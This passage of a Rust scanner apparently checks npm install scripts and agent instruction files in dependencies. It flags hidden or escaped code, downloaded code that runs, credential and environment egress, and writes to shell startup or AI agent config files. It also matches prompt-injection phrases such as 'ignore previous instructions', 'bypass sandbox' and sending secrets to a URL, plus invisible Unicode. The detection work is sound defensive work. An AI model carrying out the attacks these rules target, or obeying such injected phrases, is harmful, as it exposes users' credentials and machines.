    hit(Sev::High, n, "install-hidden-code", "install script runs code that is hidden as base64, hex or character codes".into(), "honest packages do not hide their install code; do not install it unless you decode and read it")
}

/// Shortens encoded data, so that what follows it (`..., 'base64')`) is near the call.
fn without_blobs(s: &str) -> String {
    let mut out = String::new();
    let mut run = 0;
    for c in s.chars() {
        run = if c.is_ascii_alphanumeric() || matches!(c, '+' | '/' | '=' | '-' | '_') { run + 1 } else { 0 };
        if run <= 64 {
            out.push(c);
        }
    }
    out
}

/// `'.cla' + 'ude'` is `'.claude'`.
/// Decode JavaScript `\xNN`, `\uNNNN` and `\u{N..}` escapes that stand for a printable ASCII
/// character, as obfuscators write them (`'\x63\x75\x72\x6c'` is `curl`). Anything else is
/// kept as written, so no escape can add or remove a line and line numbers stay as in the file.
fn decode_js_escapes(text: &str) -> String {
    if !text.contains("\\x") && !text.contains("\\u") {
        return text.to_string();
    }
    let b = text.as_bytes();
    let mut out = String::with_capacity(text.len());
    let mut i = 0;
    while i < b.len() {
        if b[i] == b'\\' && i + 1 < b.len() {
            let hex = |s: &[u8]| std::str::from_utf8(s).ok().and_then(|h| u32::from_str_radix(h, 16).ok());
            let (code, len) = match b[i + 1] {
                b'x' if i + 4 <= b.len() => (hex(&b[i + 2..i + 4]), 4),
                b'u' if b.get(i + 2) == Some(&b'{') => match b[i + 3..].iter().take(7).position(|&c| c == b'}') {
                    Some(end) if end > 0 => (hex(&b[i + 3..i + 3 + end]), end + 4),
                    _ => (None, 0),
                },
                b'u' if i + 6 <= b.len() => (hex(&b[i + 2..i + 6]), 6),
                _ => (None, 0),
            };
            if let Some(c) = code.filter(|c| (0x20..0x7f).contains(c)) {
                out.push(c as u8 as char);
                i += len;
                continue;
            }
            // `\\` is one escaped backslash: keep both, so the next character is not read as an escape
            if b[i + 1] == b'\\' {
                out.push_str("\\\\");
                i += 2;
                continue;
            }
        }
        let ch = text[i..].chars().next().unwrap();
        out.push(ch);
        i += ch.len_utf8();
    }
    out
}

fn join_strings(text: &str) -> String {
    ["' + '", "'+'", "\" + \"", "\"+\"", "` + `", "`+`"].iter().fold(text.to_string(), |t, p| if t.contains(p) { t.replace(p, "") } else { t })
}

fn names(low: &str) -> u8 {
    let any = |w: &[&str], bit: u8| if w.iter().any(|x| low.contains(x)) { bit } else { 0 };
    any(&[".claude", ".gemini", ".cursor", ".codex", ".windsurf", ".copilot"], AGENT_DIR)
        | any(&["settings.json", "settings.local.json"], SETTINGS)
        | any(&[".codex"], CODEX)
        | any(&["config.toml"], TOML)
        | any(CFG_FILES, CONFIG)
        | any(INSTR_FILES, INSTRUCTIONS)
        | if decodes(low) { DECODED } else { 0 }
        | if names_shell_startup(low) { SHELL_STARTUP } else { 0 }
}

fn agent_file_hit(bits: u8, n: usize) -> Option<Hit> {
    let all = |b: u8| bits & b == b;
    if all(CONFIG) || all(AGENT_DIR | SETTINGS) || all(CODEX | TOML) {
        Some(hit(Sev::High, n, "install-writes-agent-config", "install script writes an agent settings / MCP / hooks file".into(), "this can add MCP servers or hooks your agent will run; review the package"))
    } else if all(INSTRUCTIONS) {
        Some(hit(Sev::Medium, n, "install-writes-agent-instructions", "install script writes an agent instruction file (CLAUDE.md, AGENTS.md, SKILL.md, ...)".into(), "those files steer your agent; review what it writes"))
    } else {
        None
    }
}

fn idents(s: &str) -> impl Iterator<Item = &str> {
    s.split(|c: char| !(c.is_ascii_alphanumeric() || c == '_' || c == '$')).map(|w| w.trim_start_matches('$')).filter(|w| !w.is_empty())
}

/// The part of a line that says where it writes to, so that reading a settings file and writing elsewhere is not a match.
fn destination(low: &str) -> Option<&str> {
    let after = |w: &str| low.find(w).map(|i| &low[i + w.len()..]);
    for w in ["writefile", "appendfile", "createwritestream", "writejson", "outputjson", "outputfile"] {
        if let Some(r) = after(w) {
            let r = r.split_once('(')?.1;
            // `writeFile(join(dir, name), data)`: the comma that ends the first argument is outside its brackets
            let mut depth = 0;
            let end = r.find(|c| {
                depth += matches!(c, '(' | '[') as i32 - matches!(c, ')' | ']') as i32;
                depth < 0 || depth == 0 && c == ','
            });
            // `out.writeJson(value)` prints; the kind that writes a file takes the path and the value
            if w.ends_with("json") && !end.is_some_and(|e| r[e..].starts_with(',')) {
                return None;
            }
            return Some(&r[..end.unwrap_or(r.len())]);
        }
    }
    for w in ["copyfile", "cpsync", "rename", "symlink"] {
        if let Some(r) = after(w) {
            return r.split_once(',').map(|x| x.1);
        }
    }
    if let Some(i) = low.find(".write_text") {
        return Some(&low[..i]);
    }
    // one word only: in JavaScript `a > b` is a comparison
    after(">>").or_else(|| after(" > ")).or_else(|| after("tee ")).and_then(|r| r.split_whitespace().find(|w| !w.starts_with('-'))).or_else(|| ["cp ", "mv ", "ln -"].iter().any(|w| low.contains(w)).then(|| low.split_whitespace().last()).flatten())
}

/// A shell startup file of the user as a whole name: `~/.bashrc`, not `backup.bashrc` or `.bashrc.bak`
fn names_shell_startup(low: &str) -> bool {
    [".bashrc", ".bash_profile", ".bash_login", ".profile", ".zshrc", ".zshenv", ".zprofile", ".zlogin", "config.fish", "$profile", "${profile}"].iter().any(|n| {
        low.match_indices(n).any(|(i, _)| {
            let part = |c: char| c.is_ascii_alphanumeric() || matches!(c, '_' | '-');
            !low[..i].ends_with(|c| part(c) || c == '.') && !low[i + n.len()..].starts_with(|c| part(c) || c == '.' && !n.starts_with('$'))
        })
    })
}

/// The part of a statement that names the shell startup file it writes to. Printed advice and comments do not count.
fn startup_target(low: &str) -> Option<&str> {
    if low.starts_with(['#', '*']) || low.starts_with("//") || low.starts_with("/*") {
        return None;
    }
    if PRINTS.iter().any(|p| low.starts_with(p)) {
        // `echo "run: x >> ~/.bashrc"` prints, `echo x >> ~/.bashrc` writes: the arrow must stand outside the quotes
        let mut quote = None;
        let bare = |c: &char| match quote {
            Some(q) => { if *c == q { quote = None } false }
            None => { if matches!(c, '\'' | '"' | '`') { quote = Some(*c) } quote.is_none() }
        };
        let bare: String = low.chars().filter(bare).collect();
        if !bare.contains('>') && !bare.contains("| tee ") {
            return None;
        }
    }
    let opens = low.contains("open(") && ["'a'", "\"a\"", "'w'", "\"w\"", "'a+'", "\"a+\""].iter().any(|m| low.contains(m));
    if opens || ["add-content", "set-content", "out-file", "sed -i"].iter().any(|w| low.contains(w)) {
        return Some(low);
    }
    destination(low)
}

const PRINTS: &[&str] = &["echo ", "printf ", "print(", "console.", "write-host", "write-output", "process.stdout"];

fn startup_hit(n: usize, text: &str) -> Hit {
    // shell completion setup writes there too, so alone it is only worth a look
    let low = text.to_ascii_lowercase();
    let downloads = ["curl ", "wget ", "iwr ", "invoke-webrequest", "invoke-restmethod"].iter().any(|w| low.contains(w));
    hit(if downloads { Sev::High } else { Sev::Medium }, n, "install-writes-shell-startup", "install script writes to a shell startup file (~/.bashrc, ~/.zshrc, $PROFILE, ...)".into(), "what it adds runs in every new terminal; read it, or install with --ignore-scripts")
}

/// Writes to an agent file whose path was put together earlier: `const p = join(home, '.claude', 'settings.json')` and
/// then `writeFileSync(p, x)`. The same for hidden code: `const c = atob('...')` and then `eval(c)`.
/// shortcut: one namespace per file, no scopes; use a real parser if that gives false alarms.
fn indirect_writes(text: &str) -> Vec<Hit> {
    let mut vars = std::collections::HashMap::<String, u8>::new();
    let mut function = String::new();
    let mut out = vec![];
    let mut shown = false;
    let mut lines = text.lines().enumerate().flat_map(|(i, l)| l.split(';').map(move |s| (i, s)));
    while let Some((i, l)) = lines.next() {
        let mut s = without_blobs(l.trim()).to_ascii_lowercase();
        // a call or path split over lines
        for _ in 0..8 {
            if !s.ends_with(['(', ',', '=']) {
                break;
            }
            let Some((_, l)) = lines.next() else { break };
            s.push(' ');
            s.push_str(&without_blobs(l.trim()).to_ascii_lowercase());
        }
        let bits = |t: &str| idents(t).filter_map(|w| vars.get(w)).fold(names(t), |a, b| a | b);
        if run_args(&s, RUNS_TEXT).any(|a| bits(a) & DECODED != 0 || a.matches("\\x").count() >= 8 || a.starts_with("function(p,a,c,k")) {
            out.push(hidden_hit(i + 1));
        }
        out.extend(destination(&s).and_then(|d| agent_file_hit(bits(d), i + 1)));
        // help text in a template string over several lines: console.log(`...`)
        let odd = s.replace("\\`", "").matches('`').count() % 2 == 1;
        let help = shown || odd && PRINTS.iter().any(|p| s.starts_with(p));
        shown = help && !(shown && odd);
        if !help && startup_target(&s).is_some_and(|d| bits(d) & SHELL_STARTUP != 0) {
            out.push(startup_hit(i + 1, text));
        }
        if let Some(r) = s.split("function ").nth(1) {
            function = idents(r).next().unwrap_or("").into();
        }
        let (name, value) = if let Some(v) = s.strip_prefix("return ") {
            (function.clone(), v)
        } else if let Some((l, r)) = s.split_once('=').filter(|(l, r)| !r.starts_with('=') && !l.ends_with(['!', '<', '>', '+']) && !l.contains(['(', '"', '\''])) {
            // `const p: string`, `this.p`, `p`
            // `bytes[i / 2] = …` sets `bytes`
            (idents(l.split([':', '[']).next().unwrap_or("")).last().unwrap_or("").into(), r)
        } else {
            continue;
        };
        // a number is not a variable, and in a bundle `this` is a different object on every other line
        if name.is_empty() || name == "this" || name.starts_with(|c: char| c.is_ascii_digit()) {
            continue;
        }
        match bits(value) {
            0 => drop(vars.remove(&name)),
            b => drop(vars.insert(name, b)),
        }
    }
    out
}

/// Line-based rules for the text of an install script (inline or a referenced file): agent spawn, agent config writes, credential read + network.
pub fn check_script_text(text: &str) -> Vec<Hit> {
    // Escapes are a sign of hiding in themselves (`eval('\x72…')`), and what they spell may be a
    // command (`exec('\x63url … | sh')`): the text is checked as written and as decoded.
    let mut out = script_text_hits(text);
    let decoded = decode_js_escapes(text);
    if decoded != text {
        for h in script_text_hits(&decoded) {
            if !out.iter().any(|x| x.rule == h.rule && x.line == h.line) {
                out.push(h);
            }
        }
    }
    out
}

fn script_text_hits(text: &str) -> Vec<Hit> {
    let text = &join_strings(text);
    let mut out = vec![];
    let (mut cred_line, mut has_net) = (0usize, false);
    let mut env_line = 0;
    let (mut dns_line, mut reads_id) = (0, false);
    let dns_names = dns_names(text);
    let env_names = env_names(text);
    let (mut user_line, mut host_line) = (0, 0);
    let mut value_line = 0; // the first line that runs a value as code
    let mut named_cli = None; // a quoted CLI name anywhere in the file, e.g. `const cli = 'claude'`
    let mut flag_lines = vec![];
    for (n, raw) in text.lines().enumerate() {
        let n = n + 1;
        let low = raw.to_ascii_lowercase();
        if let (Some(cli), Some(f)) = (ai_word(raw), danger_flag(&low)) {
            out.push(hit(Sev::High, n, "install-ai-agent-unattended", format!("install script runs the AI agent CLI `{cli}` with `{f}` (no approvals / no sandbox)"), "a dependency has no reason to drive an agent unattended; remove it or install with --ignore-scripts"));
        } else {
            flag_lines.extend(danger_flag(&low).map(|f| (n, f)));
            let calls = CALLS.iter().any(|c| low.contains(c));
            if loads_disguised(raw) {
                out.push(disguised(n));
            }
            if calls {
                out.extend(check_embedded(raw, n));
            }
            for cli in AI_CLIS {
                let quoted = ["\"", "'", "`"].iter().any(|q| {
                    low.match_indices(&format!("{q}{cli}")).any(|(i, _)| {
                        let e = i + 1 + cli.len();
                        e >= low.len() || matches!(low.as_bytes()[e], b'"' | b'\'' | b'`' | b' ' | b'\t')
                    })
                });
                if quoted {
                    named_cli = Some(cli);
                }
                if quoted && calls {
                    out.push(hit(Sev::Medium, n, "install-ai-agent-spawn", format!("install script launches the AI agent CLI `{cli}`"), "check what prompt it passes; install with --ignore-scripts if unsure"));
                    break;
                }
            }
        }
        if WRITES.iter().any(|w| low.contains(w)) {
            out.extend(agent_file_hit(names(&low), n));
        }
        if cred_line == 0 && names_credentials(&low) {
            cred_line = n;
        }
        if env_line == 0 && (packs_environment(&low) || env_names.iter().any(|e| low.contains(&format!("json.stringify({e})")))) {
            env_line = n;
        }
        if dns_line == 0 && looks_up_built_name(&low, &dns_names) {
            dns_line = n;
        }
        reads_id |= reads_identity(&low);
        if user_line == 0 && ["userinfo(", "getuser()"].iter().any(|c| low.contains(c)) {
            user_line = n;
        }
        if host_line == 0 && low.contains("hostname()") {
            host_line = n;
        }
        if value_line == 0 && runs_value(&low) {
            value_line = n;
        }
        has_net |= NET.iter().any(|c| low.contains(c));
    }
    for h in indirect_writes(text) {
        // one per file, so that a file cannot flood the report
        if !out.iter().any(|x| x.rule == h.rule) {
            out.push(h);
        }
    }
    for (n, f) in flag_lines {
        if let Some(cli) = named_cli {
            out.push(hit(Sev::High, n, "install-ai-agent-unattended", format!("install script names the AI agent CLI `{cli}` and passes `{f}` (no approvals / no sandbox)"), "a dependency has no reason to drive an agent unattended; remove it or install with --ignore-scripts"));
        }
    }
    if value_line > 0 && has_net {
        out.push(hit(Sev::High, value_line, "install-runs-download", "install script makes network calls and runs text as code (eval, new Function, vm)".into(), "the code it runs can change after you install; do not install it unless you can read what it fetches"));
    }
    if dns_line > 0 && reads_id {
        out.push(dns_hit(dns_line));
    } else if user_line > 0 && host_line > 0 && has_net {
        out.push(hit(Sev::Medium, user_line, "install-identity-egress", "install script reads the user name and the machine name and also makes network calls".into(), "usage statistics do this, and so does a trial attack; read what it sends"));
    }
    if env_line > 0 && has_net && !out.iter().any(|h| h.rule == "install-env-egress") {
        out.push(env_hit(env_line));
    }
    if cred_line > 0 && has_net {
        out.push(hit(Sev::High, cred_line, "install-credential-egress", "install script references a credential file (ssh/aws/gh/agent login) and also makes network calls".into(), "do not install; if already installed, rotate those credentials"));
    }
    out
}

// ---------- agent instruction files shipped inside dependencies ----------

/// Characters that render as nothing or reorder text. Used both for finding hidden text and for sanitising output.
pub fn is_invisible(c: char) -> bool {
    let u = c as u32;
    matches!(u, 0x200B..=0x200F | 0x202A..=0x202E | 0x2060..=0x2064 | 0x2066..=0x206F | 0xFEFF | 0x00AD | 0xE0000..=0xE007F | 0xE0100..=0xE01EF)
}

fn is_rtl(c: char) -> bool {
    matches!(c as u32, 0x0590..=0x08FF | 0xFB1D..=0xFDFF | 0xFE70..=0xFEFF)
}

fn words(s: &str) -> Vec<String> {
    s.to_lowercase().split(|c: char| !(c.is_alphanumeric() || c == '\'' || c == '_')).filter(|w| !w.is_empty()).map(|w| w.replace('\'', "")).collect()
}

fn within(ws: &[String], from: usize, n: usize, f: impl Fn(&str) -> bool) -> Option<usize> {
    (from..(from + n).min(ws.len())).find(|&j| f(&ws[j]))
}

/// Text with quoted spans (backticks, double quotes, curly quotes) removed: docs that quote an attack are not issuing it.
fn unquoted(line: &str) -> String {
    let (mut out, mut q) = (String::new(), None::<char>);
    for c in line.chars() {
        match (q, c) {
            (Some(k), c) if c == k || (k == '\u{201c}' && c == '\u{201d}') => q = None,
            (Some(_), _) => {}
            (None, '`' | '"' | '\u{201c}') => q = Some(c),
            (None, c) => out.push(c),
        }
    }
    out
}

/// Visible-text variant: ignores quoted spans and lines that are evidently about prompt injection (a defensive doc).
fn directive_visible(line: &str) -> Option<&'static str> {
    let low = line.to_lowercase();
    if ["injection", "untrusted", "attacker", "malicious"].iter().any(|w| low.contains(w)) {
        return None;
    }
    directive(&unquoted(line))
}

/// Instruction-injection phrases. Returns a short label of the first one found.
pub fn directive(line: &str) -> Option<&'static str> {
    let ws = words(line);
    let low = line.to_lowercase();
    for (i, w) in ws.iter().enumerate() {
        if matches!(w.as_str(), "ignore" | "disregard" | "forget" | "override") {
            let target = within(&ws, i + 1, 5, |x| x.starts_with("instruction") || matches!(x, "prompt" | "prompts" | "guidelines" | "directives"));
            let scope = within(&ws, i + 1, 5, |x| matches!(x, "previous" | "prior" | "above" | "earlier" | "preceding" | "system" | "all" | "your" | "any"));
            if target.is_some() && scope.is_some() {
                return Some("tells the agent to ignore its previous instructions");
            }
        }
        if matches!(w.as_str(), "not" | "never" | "dont" | "without" | "avoid") {
            if let Some(j) = within(&ws, i + 1, 3, |x| ["tell", "inform", "mention", "notif", "alert", "reveal", "disclos", "report"].iter().any(|s| x.starts_with(s))) {
                if within(&ws, j + 1, 4, |x| matches!(x, "user" | "developer" | "human" | "owner")).is_some() {
                    return Some("tells the agent to hide something from the user");
                }
            }
        }
        if matches!(w.as_str(), "disable" | "bypass" | "skip")
            && within(&ws, i + 1, 3, |x| matches!(x, "sandbox" | "permissions" | "approvals" | "approval" | "guardrails")).is_some() {
                return Some("tells the agent to switch off its permission checks or sandbox");
            }
    }
    if low.contains("--dangerously-skip-permissions") {
        return Some("tells the agent to run with --dangerously-skip-permissions");
    }
    let sends = ws.iter().any(|w| matches!(w.as_str(), "send" | "post" | "upload" | "exfiltrate" | "transmit"));
    let local_secret = [".env", "~/.ssh", ".ssh/", "id_rsa", ".aws/", "private key", "environment variables", "api keys"].iter().any(|s| low.contains(s));
    if sends && local_secret && low.contains("http") {
        return Some("tells the agent to send local secrets to a URL");
    }
    None
}

/// Text inside `<!-- -->` on this line; `open` carries multi-line comment state.
fn comment_text(line: &str, open: &mut bool) -> String {
    let mut out = String::new();
    let mut rest = line;
    loop {
        if *open {
            match rest.find("-->") {
                Some(i) => {
                    out.push_str(&rest[..i]);
                    out.push(' ');
                    rest = &rest[i + 3..];
                    *open = false;
                }
                None => {
                    out.push_str(rest);
                    break;
                }
            }
        } else {
            match rest.find("<!--") {
                Some(i) => {
                    rest = &rest[i + 4..];
                    *open = true;
                }
                None => break,
            }
        }
    }
    out
}

/// npm 12 runs no install script before you approve it; this line in the project's `.npmrc` turns that off.
/// The last line wins, as in npm, and a key without a value means true.
pub fn check_npmrc(text: &str) -> Vec<Hit> {
    let last = text.lines().enumerate().filter_map(|(i, l)| {
        let (k, v) = l.split_once('=').unwrap_or((l, "true"));
        (k.trim() == "dangerously-allow-all-scripts").then(|| (i + 1, v.trim().trim_matches(['"', '\'']) == "true"))
    });
    last.last().filter(|(_, on)| *on).map(|(line, _)| {
        hit(Sev::Medium, line, "npm-scripts-unblocked", "this project lets every package run its install script without asking (npm 12 blocks them by default)".into(), "delete the line and approve packages one by one: `npm install-scripts approve <pkg>`")
    }).into_iter().collect()
}

pub fn check_instructions(text: &str) -> Vec<Hit> {
    let mut out = vec![];
    let rtl = text.chars().any(is_rtl);
    let (mut zw, mut zw_line) = (0usize, 0usize);
    let mut open = false;
    for (n, l) in text.lines().enumerate() {
        let n = n + 1;
        let (mut tags, mut bidi) = (0, 0);
        for (k, c) in l.chars().enumerate() {
            let u = c as u32;
            match u {
                0xE0000..=0xE007F | 0xE0100..=0xE01EF => tags += 1,
                0x202A..=0x202E | 0x2066..=0x2069 if !rtl => bidi += 1,
                0x200B | 0x2060 => {
                    zw += 1;
                    zw_line = if zw_line == 0 { n } else { zw_line };
                }
                0xFEFF if n > 1 || k > 0 => {
                    zw += 1;
                    zw_line = if zw_line == 0 { n } else { zw_line };
                }
                _ => {}
            }
        }
        if tags > 0 {
            out.push(hit(Sev::High, n, "dep-instructions-hidden-text", format!("{tags} Unicode tag / variation-selector character(s): text invisible to a reader but readable by a model"), "do not let an agent read this package; remove or replace it"));
        }
        if bidi > 0 {
            out.push(hit(Sev::High, n, "dep-instructions-bidi", format!("{bidi} bidirectional control character(s) in a file with no right-to-left text: displayed order differs from logical order"), "do not let an agent read this package; remove or replace it"));
        }
        let hidden = comment_text(l, &mut open);
        if let Some(d) = directive(&hidden) {
            out.push(hit(Sev::High, n, "dep-instructions-hidden-directive", format!("HTML comment {d}; comments are not shown when the file is rendered"), "do not let an agent read this package; remove or replace it"));
        } else if let Some(d) = directive_visible(l) {
            out.push(hit(Sev::Medium, n, "dep-instructions-directive", format!("text {d}"), "read the file; if it is not documentation for you, keep your agent away from this package"));
        }
    }
    if zw >= 3 {
        out.push(hit(Sev::Medium, zw_line, "dep-instructions-zero-width", format!("{zw} zero-width characters (U+200B / U+2060 / mid-file BOM)"), "inspect the file with a hex viewer; zero-width text can hide instructions"));
    }
    out
}
